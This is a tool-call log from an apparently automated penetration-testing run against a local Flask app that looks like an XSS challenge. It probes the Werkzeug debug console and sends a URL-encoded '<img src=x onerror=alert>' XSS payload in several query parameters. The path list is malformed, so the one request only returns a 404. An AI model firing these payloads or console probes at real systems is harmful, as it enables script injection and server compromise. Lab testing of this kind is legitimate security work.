# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-6
- **Identifier**: check_flask_debug_and_alt_path
- **Call ID**: 3JFk7NkI2BHFuCTLt1gHciycWAb

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
base-url: http://127.0.0.1:32851
concurrent: 5
delay-seconds: 0
https: auto
max-body-size: 4096
method: GET
paths: \n/console\n/page\n/page?name=XSS\n/page?name=%3Cimg%20src%3Dx%20onerror%3Dalert('XSS')%3E\n/page?input=%3Cimg%20src%3Dx%20onerror%3Dalert('XSS')%3E\n/page?data=%3Cimg%20src%3Dx%20onerror%3Dalert('XSS')%3E\n/page?q=%3Cimg%20src%3Dx%20onerror%3Dalert('XSS')%3E\n/static/css/xss/xss7.css\n/static/css/xss/xss1.css\n/static/css/xss/xss2.css\n
redirect-times: 0
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 1
[info] Concurrency: 5, Delay: 0.00s, Timeout: 10s
[info] Starting concurrent batch requests...
[info] [1/1] \n/console\n/page\n/page?name=XSS\n/page?name=%3Cimg%20src%3Dx%20onerror%3Dalert('XSS')%3E\n/page?input=%3Cimg%20src%3Dx%20onerror%3Dalert('XSS')%3E\n/page?data=%3Cimg%20src%3Dx%20onerror%3Dalert('XSS')%3E\n/page?q=%3Cimg%20src%3Dx%20onerror%3Dalert('XSS')%3E\n/static/css/xss/xss7.css\n/static/css/xss/xss1.css\n/static/css/xss/xss2.css\n -> Status: 404, Size: 232 bytes
[info] === Batch Request Summary ===
[info] Total: 1, Success: 1, Filtered: 0, Errors: 0
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-489261238.txt
[info] === Batch HTTP Request Results ===
Total Requests: 1
Successful: 1
Filtered: 0
Errors: 0

--- Request #1 ---
Path: \n/console\n/page\n/page?name=XSS\n/page?name=%3Cimg%20src%3Dx%20onerror%3Dalert('XSS')%3E\n/page?input=%3Cimg%20src%3Dx%20onerror%3Dalert('XSS')%3E\n/page?data=%3Cimg%20src%3Dx%20onerror%3Dalert('XSS')%3E\n/page?q=%3Cimg%20src%3Dx%20onerror%3Dalert('XSS')%3E\n/static/css/xss/xss7.css\n/static/css/xss/xss1.css\n/static/css/xss/xss2.css\n
Status: 404
Size: 232 bytes
HTTPS: false
Response:
HTTP/1.0 404 NOT FOUND
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Fri, 04 Dec 2026 01:47:15 GMT
Content-Length: 232

<!DOCTYPE HTML PUBLIC "-//W3C//DTD HTML 3.2 Final//EN">
<title>404 Not Found</title>
<h1>Not Found</h1>
<p>The requested URL was not found on the server. If you entered the URL manually please check your spelling and try again.</p>



[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 1      \n/console\n/page\n/page?name=XSS\n/page?name...   404      232       
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
